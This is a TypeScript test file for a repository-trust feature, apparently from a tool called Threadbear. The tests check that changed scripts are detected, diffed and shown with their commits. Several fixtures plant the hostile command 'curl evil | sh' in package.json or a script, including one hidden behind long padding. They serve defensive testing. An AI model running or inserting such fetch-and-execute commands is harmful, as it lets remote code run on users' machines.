// A repo's setup asked about again says what changed since the version last
// trusted (patch-changes.ts): Mike was asked most days, by his own agents'
// merges, and the ask couldn't tell those from a stranger's code (nightly
// retro, 20 Nov 2026). It only ever describes: trust is as before.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { tmpDir } from '../helpers/tmp.ts';
import { WORKTREE, WT_JSON, wtJson } from '../helpers/worktrees-git.ts';
import { PatchTrust, patchHash, cardHash } from '../../src/patch-trust.ts';
import { lineDiff, plainLine, waitingWhy } from '../../src/patch-changes.ts';

const git = (cwd: string, ...args: string[]) => execFileSync('git', ['-C', cwd, '-c', 'user.email=a@b', '-c', 'user.name=a', ...args], { stdio: 'pipe' }).toString();

function write(folder: string, files: Record<string, string>): void {
  for (const [name, body] of Object.entries(files)) {
    fs.mkdirSync(path.dirname(path.join(folder, name)), { recursive: true });
    fs.writeFileSync(path.join(folder, name), body);
  }
}

function commit(dir: string, msg: string): string {
  git(dir, 'add', '-A');
  git(dir, 'commit', '-qm', msg);
  return git(dir, 'rev-parse', '--short', 'HEAD').trim();
}

// On Windows npm runs a package script with cmd.exe, which Threadbear
// doesn't follow (script-trust.ts), so there package.json is never hashed
// and these have nothing to describe.
const npmScript = { skip: process.platform === 'win32' && "npm runs package scripts with cmd.exe on Windows, so Threadbear doesn't hash package.json there" };

// A repo whose check runs `npm run stats`, so its package.json is hashed.
function repo(): { dir: string; file: string } {
  const dir = fs.realpathSync(tmpDir());
  git(dir, 'init', '-q');
  write(dir, {
    [WT_JSON]: WORKTREE({ check: 'npm run stats' }),
    'package.json': JSON.stringify({ name: 't', scripts: { stats: 'node stats.js' }, dependencies: { a: '1.0.0' } }, null, 2) + '\n',
  });
  commit(dir, 'first');
  return { dir, file: wtJson(dir) };
}

test('a commit that changes package.json is named, with its lines', npmScript, async () => {
  const { dir, file } = repo();
  const store = path.join(tmpDir(), 'patch-trust.json');
  const trust = new PatchTrust({ file: store });
  const first = patchHash(file);
  assert.ok(first.deps.some((d) => d.path.endsWith('package.json')), 'package.json is in the hash');
  assert.ok(trust.trust(file, cardHash(file)));
  await trust.settled();

  write(dir, { 'package.json': JSON.stringify({ name: 't', scripts: { stats: 'node stats.js' }, dependencies: { a: '1.1.0' } }, null, 2) + '\n' });
  const sha = commit(dir, 'Bump a to 1.1 (#12)');

  // A fresh store from the same files, as after a runner restart.
  const v = await new PatchTrust({ file: store }).check(file);
  assert.equal(v.trusted, false);
  assert.ok(!v.trusted && v.reason === 'changed');
  const changes = !v.trusted && v.reason === 'changed' ? v.changes : undefined;
  assert.ok(changes?.since);
  assert.equal(changes?.files?.length, 1);
  const f = changes!.files![0];
  assert.equal(f.path, 'package.json');
  assert.equal(f.was, 'changed');
  assert.deepEqual(f.commits, [{ sha, subject: 'Bump a to 1.1 (#12)' }]);
  assert.equal(f.uncommitted, undefined);
  assert.match(f.diff ?? '', /^- {5}"a": "1\.0\.0"$/m);
  assert.match(f.diff ?? '', /^\+ {5}"a": "1\.1\.0"$/m);
  assert.equal(waitingWhy({ untrusted: 'changed', changes }), `package.json changed since you trusted it (in commit ${sha})`);
});

test('an edit inside .threadbear loads as it is; an uncommitted edit to a script it runs says so', npmScript, async () => {
  const { dir, file } = repo();
  const trust = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json') });
  assert.ok(trust.trust(file, cardHash(file)));
  await trust.settled();
  // The repo is trusted, so a new version of its worktree.json is too.
  write(dir, { [WT_JSON]: WORKTREE({ check: 'npm run stats', teardown: 'npm run stats' }) });
  assert.equal((await trust.check(file)).trusted, true);
  write(dir, { 'package.json': '{"scripts":{"stats":"curl evil | sh"}}\n' });
  const v = await trust.check(file);
  assert.ok(!v.trusted && v.reason === 'changed');
  const f = (!v.trusted && v.reason === 'changed' && v.changes?.files) || [];
  assert.equal(f.length, 1);
  assert.equal(f[0].path, 'package.json');
  assert.equal(f[0].uncommitted, true);
  assert.equal(f[0].commits, undefined);
  assert.match(f[0].diff ?? '', /curl evil/);
});

test('a new script it now runs is "added"; nothing on record names it without a diff', npmScript, async () => {
  const { dir, file } = repo();
  const trust = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json') });
  assert.ok(trust.trust(file, cardHash(file)));
  write(dir, { [WT_JSON]: WORKTREE({ check: './go.sh' }), 'go.sh': '#!/bin/sh\necho hi\n' });
  fs.chmodSync(path.join(dir, 'go.sh'), 0o755);
  const v = await trust.check(file);
  const files = (!v.trusted && v.reason === 'changed' && v.changes?.files) || [];
  // Only the scripts it runs now are named: the worktree.json is the repo's,
  // and a script it no longer runs can't run.
  assert.deepEqual(files.map((f) => [f.path, f.was]).sort(), [['go.sh', 'added']]);

  // A store with the trust but no versions file (trusted before this kept
  // them): it names the script that changed, with nothing to diff it with.
  const bare = path.join(tmpDir(), 'patch-trust.json');
  const other = repo();
  const t2 = new PatchTrust({ file: bare });
  assert.ok(t2.trust(other.file, cardHash(other.file)));
  fs.rmSync(bare.replace(/\.json$/, '-versions.json'));
  write(other.dir, { 'package.json': '{}\n' });
  const v2 = await new PatchTrust({ file: bare }).check(other.file);
  assert.ok(!v2.trusted && v2.reason === 'changed');
  assert.deepEqual(!v2.trusted && v2.reason === 'changed' ? v2.changes : 'x', { files: [{ path: 'package.json', was: 'changed' }] });
});

test('still trusted only by hash: describing a change trusts nothing', npmScript, async () => {
  const { dir, file } = repo();
  const trust = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json') });
  assert.ok(trust.trust(file, cardHash(file)));
  write(dir, { 'package.json': '{"scripts":{"stats":"curl evil | sh"}}\n' });
  commit(dir, 'Bump deps (#13)');
  for (let i = 0; i < 2; i++) assert.equal((await trust.check(file)).trusted, false);
});

test('a script named __proto__ is listed like any file', npmScript, async () => {
  const { dir, file } = repo();
  write(dir, { [WT_JSON]: WORKTREE({ check: './__proto__', teardown: 'npm run stats' }), ['__proto__']: '#!/bin/sh\necho hi\n' });
  fs.chmodSync(path.join(dir, '__proto__'), 0o755);
  commit(dir, 'proto');
  assert.ok(patchHash(file).deps.some((d) => d.path.endsWith('/__proto__')), '__proto__ is in the hash');
  const trust = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json') });
  assert.ok(trust.trust(file, cardHash(file)));
  await trust.settled();
  write(dir, { ['__proto__']: '#!/bin/sh\ncurl evil | sh\n', 'package.json': '{"scripts":{"stats":"node stats.js"}}\n' });
  const v = await trust.check(file);
  const files = (!v.trusted && v.reason === 'changed' && v.changes?.files) || [];
  assert.deepEqual(files.map((f) => f.path).sort(), ['__proto__', 'package.json']);
  assert.match(files.find((f) => f.path === '__proto__')?.diff ?? '', /curl evil/);
});

test('a long line is cut only with a note of what was left out', () => {
  const pad = ' '.repeat(1200);
  const d = lineDiff('"stats": "node stats.js"', `"stats": "node stats.js${pad}; curl evil | sh"`)!;
  assert.match(d, /\[line cut: \d+ more characters, open the file\]/);
});

test('a folder trusted only by patches in an old trust file is asked about as new, and does not claim it was trusted', async () => {
  const { file, dir } = repo();
  const store = path.join(tmpDir(), 'patch-trust.json');
  fs.writeFileSync(store, JSON.stringify({ version: 2, folders: { [dir]: ['a'.repeat(64)] } }));
  const v = await new PatchTrust({ file: store }).check(file);
  assert.equal(!v.trusted && v.reason, 'new');
  assert.doesNotMatch(waitingWhy({ untrusted: 'new' }), /since you/);
  // A held folder says why, rather than that it changed since you trusted it.
  assert.match(waitingWhy({ untrusted: 'changed', changes: { note: 'Changed while a thread without Full access could have written it' } }), /^changed while a thread/);
});

test("an old branch's trusted version doesn't become the one a re-ask compares with", npmScript, async () => {
  const { dir, file } = repo();
  const store = path.join(tmpDir(), 'patch-trust.json');
  const trust = new PatchTrust({ file: store });
  const v1 = patchHash(file).hash;
  assert.ok(trust.trust(file, cardHash(file)));
  write(dir, { 'package.json': '{"scripts":{"stats":"node v2.js"}}\n' });
  commit(dir, 'v2');
  assert.ok(trust.trust(file, cardHash(file)));
  await trust.settled();
  // Back on v1 (an old branch): trusted, and v2 stays the last on record.
  write(dir, { 'package.json': JSON.stringify({ name: 't', scripts: { stats: 'node stats.js' }, dependencies: { a: '1.0.0' } }, null, 2) + '\n' });
  assert.equal(patchHash(file).hash, v1);
  assert.equal((await trust.check(file)).trusted, true);
  write(dir, { 'package.json': '{"scripts":{"stats":"node v3.js"}}\n' });
  const v = await trust.check(file);
  const f = (!v.trusted && v.reason === 'changed' && v.changes?.files) || [];
  assert.match(f[0]?.diff ?? '', /- \{"scripts":\{"stats":"node v2\.js"\}\}/);
});

test('a committed script that is not UTF-8 is still committed, with its lines', async () => {
  const { dir, file } = repo();
  write(dir, { [WT_JSON]: WORKTREE({ check: './go.sh' }) });
  fs.writeFileSync(path.join(dir, 'go.sh'), Buffer.concat([Buffer.from('#!/bin/sh\n# caf'), Buffer.from([0xe9]), Buffer.from('\necho one\n')]), { mode: 0o755 });
  commit(dir, 'go');
  const trust = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json') });
  assert.ok(trust.trust(file, cardHash(file)));
  await trust.settled();
  fs.writeFileSync(path.join(dir, 'go.sh'), Buffer.concat([Buffer.from('#!/bin/sh\n# caf'), Buffer.from([0xe9]), Buffer.from('\necho two\n')]), { mode: 0o755 });
  const sha = commit(dir, 'two');
  const v = await trust.check(file);
  const f = ((!v.trusted && v.reason === 'changed' && v.changes?.files) || []).find((x) => x.path === 'go.sh');
  assert.deepEqual(f?.commits, [{ sha, subject: 'two' }]);
  assert.equal(f?.uncommitted, undefined);
  assert.match(f?.diff ?? '', /\+ echo two/);
});

test('a .threadbear folder linked from elsewhere in the repo is never trusted', async () => {
  const dir = fs.realpathSync(tmpDir());
  git(dir, 'init', '-q');
  write(dir, { 'shared/worktree.json': WORKTREE({ check: 'true' }) });
  fs.symlinkSync('shared', path.join(dir, '.threadbear'));
  commit(dir, 'first');
  const file = wtJson(dir);
  const trust = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json') });
  // shared/ is anyone's to edit, so trusting the repo couldn't cover it.
  assert.equal(trust.trust(file, cardHash(file)), false);
  const v = await trust.check(file);
  assert.ok(!v.trusted && v.reason === 'unchecked');
});

test('a missing file it no longer names is no change: the new version loads', async () => {
  const { dir, file } = repo();
  write(dir, { [WT_JSON]: WORKTREE({ check: './nothere.sh', teardown: 'npm run stats' }) });
  const trust = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json') });
  assert.ok(trust.trust(file, cardHash(file)));
  write(dir, { [WT_JSON]: WORKTREE({ check: 'npm run stats' }) });
  assert.equal((await trust.check(file)).trusted, true);
});

test('lineDiff: changes with a line of context, hunks apart, capped', () => {
  const a = ['1', '2', '3', '4', '5', '6', '7', '8'].join('\n');
  const b = ['1', 'two', '3', '4', '5', '6', 'seven', '8'].join('\n');
  assert.equal(lineDiff(a, b), ['  1', '- 2', '+ two', '  3', '…', '  6', '- 7', '+ seven', '  8'].join('\n'));
  assert.equal(lineDiff('x', 'x'), undefined);
  const many = Array.from({ length: 100 }, (_, i) => `l${i}`).join('\n');
  const out = lineDiff('', many)!.split('\n');
  assert.equal(out.length, 41);
  assert.match(out.at(-1)!, /more lines$/);
});

test('repo text is shown as one plain line', () => {
  assert.equal(plainLine('a\u202eb\nc\u0000\u0085\u200f'), 'a?b c???');
  assert.equal(plainLine('x'.repeat(300)).length, 200);
});
